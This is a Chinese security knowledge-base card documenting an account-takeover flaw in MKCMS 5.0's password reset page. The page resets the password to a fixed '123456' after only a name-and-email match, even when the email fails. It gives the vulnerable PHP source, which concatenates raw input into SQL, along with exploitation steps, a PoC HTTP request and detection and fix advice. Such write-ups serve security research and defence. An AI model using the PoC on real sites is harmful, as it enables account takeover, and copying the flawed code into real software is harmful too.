---
id: web-generic-auth-mkcms-repass-username-email-match-hardcoded-123456
title: MKCMS 5.0 ucenter/repass.php 任意用户密码重置：仅凭 name+email 匹配即先把密码改成 md5(123456)，邮件发送失败也生效
type: scenario
domain: web
path: web/generic/auth
technique: mkcms-repass-email-match-hardcoded-123456-reset
tags:
- web
- auth
- password-reset
- logic-flaw
- account-takeover
- php
- mkcms
- cms
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
affected_versions: MKCMS 5.0
verification:
  verified_by: V1355
  verified_at: '2026-12-17T09:58:20+08:00'
  notes: 已对照原文全文与 5 张图片核对：repass.php 源码（name/email 双匹配即 md5(123456) update，后发信）、图 05 的 302+「找回密码失败」与 MySQLMonitor 日志 update u_password=e10adc3949ba59abbe56e057f20f883e where u_name="CoolCat"、图 04 的 mkcms_manager dump 均一致；cve 为空；affected_versions=MKCMS 5.0 为原文标题与正文明确写明的版本，保留；dedup 复跑 top 候选（随机口令小空间爆破、supercms 找回邮箱注入）均非同链，dedup_review 成立；无 CTF/来源/URL/作者/文章 ID；domain=web 与 path web/generic/auth 首段一致。未验证点：原文只说「过滤了单引号」未指明实现，卡内以 addslashes 类全局过滤表述属合理推断；未在本机复现。
url: /docs/web/generic/auth/web-generic-auth-mkcms-repass-username-email-match-hardcoded-123456/
draft: false
kb_aliases:
- MKCMS 任意用户密码重置
- mkcms repass.php 重置
- repass.php 密码重置 123456
- 找回密码 先改密 后发信
- 邮件发送失败 密码已重置
---

## 一句话结论

MKCMS 5.0 的 `ucenter/repass.php`「找回密码」只校验 POST 的 `name`（用户名）与 `email` 是否与 `mkcms_user` 中某条记录匹配，匹配后**先把密码 `update` 成 `md5(123456)`**，然后才去发邮件告知「您的初始密码为 123456」；邮件发送失败（页面提示「找回密码失败」）也不影响已经发生的改密。无需登录、无需密保/验证码，只要知道目标用户名+邮箱，把密码重置成 123456 后直接登录接管。

## 原理

- **源码（ucenter/repass.php）**：

  ```php
  if(isset($_POST['submit'])){
    $username = stripslashes(trim($_POST['name']));
    $email = trim($_POST['email']);
    $query = mysql_query("select u_id from mkcms_user where u_name='$username' and u_email='$email'");
    if(!! $row = mysql_fetch_array($query)){
      $_data['u_password'] = md5(123456);
      $sql = 'update mkcms_user set '.arrtoupdate($_data).' where u_name="'.$username.'"';
      if (mysql_query($sql)) {
        ... $smtp->sendmail($email, $smtpMail, $emailTitle, "…您的初始密码为123456…", $mailType);
        if($rs==true){ echo '请登录到您的邮箱查看您的密码！'; } else { echo "找回密码失败"; }
      }
    }
  }
  ```

- **缺陷 1（无归属验证）**：整个流程没有密保、邮箱验证码、token 等任何「证明你是本人」的步骤，只看 `name` 与 `email` 是否能同时命中 `where u_name='$username' and u_email='$email'`。
- **缺陷 2（先改密后发信 + 固定新密码）**：`update mkcms_user set u_password = md5(123456) where u_name=...` 在发邮件之前执行，且新密码写死为固定值 `123456`；邮件只是通知，发送成功与否都不回滚改密。
- **结果**：即使 SMTP 不可用或邮箱是编造的、HTTP 响应显示「找回密码失败」，MySQL 里该用户 `u_password` 已经变成 `e10adc3949ba59abbe56e057f20f883e`（md5("123456")）。用 `name` 的用户名 + `123456` 即可登录。
- **匹配条件的获取**：需要一对真实的用户名+邮箱（`u_name` 与 `u_email` 双匹配）。可通过注册处查重提示、用户枚举、SQL 注入 dump 等拿到（原文同站的 `ucenter/reg.php` `name` 布尔盲注即属此类，见关联卡）。
- **单引号**：该入口对单引号有全局过滤（站点引入 360 的 safe.php/addslashes 类过滤），不能靠注入绕过双匹配；本漏洞也不需要注入。

## 触发条件

- 目标为 MKCMS 5.0（原文标题版本），`/ucenter/repass.php` 可匿名 POST 访问；
- 已知目标用户的用户名与邮箱（`mkcms_user` 表内 u_name/u_email 同时匹配）；
- 无需登录、无需任何验证码/密保。

## 利用步骤

1. 收集「用户名 + 邮箱」对（注册页提示、用户中心回显、SQL 注入 dump、社工等）。
2. 匿名 `POST /ucenter/repass.php`：`name=<username>&email=<email>&submit=`。
3. 看响应可能提示「找回密码失败」（邮件没发出很正常）——此时数据库密码已被重置为 `md5(123456)`（用 MySQL 日志监控工具如 MySQLMonitor 可见 update 语句）。
4. 用该用户名 + 密码 `123456` 登录，账号接管。

## PoC

```http
POST /ucenter/repass.php HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<任意>

name=CoolCat&email=CoolCat%40qq.com&submit=
```

```text
# 响应（302 location: index.php）正文含：找回密码失败（但 SQL 已经执行）：
select u_id from mkcms_user where u_name='CoolCat' and u_email='CoolCat@qq.com'
update mkcms_user set 'u_password' = "e10adc3949ba59abbe56e057f20f883e" where u_name="CoolCat"
# e10adc3949ba59abbe56e057f20f883e = md5('123456')

# 然后直接登录：CoolCat / 123456
```

## 变体与关联

- 同类「固定口令 123456 重置」：[[web-generic-auth-ignoreauth-resetpass-username-hardcoded-password]]（Spring Boot @IgnoreAuth resetPass，username 即重置为 123456）。
- 同类「用户名+邮箱找回」：[[web-generic-auth-password-reset-rand-smallspace-captcha-reuse-bruteforce]]（重置为 rand 随机口令，靠小空间+验证码复用爆破）。
- 同产品的 SQL 注入（可 dump 管理员表/用户信息）：[[web-generic-sqli-mkcms-ucenter-stripslashes-active-reg]]；同产品 Cookie 鉴权问题：[[web-generic-auth-mkcms-cookie-credential-db-compare]]。
- 变体：把「先改密后发信」改成「验证通过且邮件发送成功后再改密」即修复；同类逻辑缺陷也见于「发信失败仍提示成功」或「改密与发信顺序颠倒」的找回密码实现。
- 边界：不知道用户名与邮箱的对应关系时打不中；站点若在找回密码前加了密保/验证码/token 校验则失效。

## 检测与防御

- 检测：同一 IP 对 `/ucenter/repass.php` 的高频 POST；`mkcms_user.u_password` 被更新为 `e10adc3949ba59abbe56e057f20f883e`（md5(123456)）；HTTP 响应「找回密码失败」但数据库已发生 update。
- 防御：找回前验证归属（邮箱验证码/token/密保）；改密放到验证通过且邮件发送成功之后；新密码用随机值或一次性重置链接（token 短时效），禁止固定 123456；对找回密码接口限流。
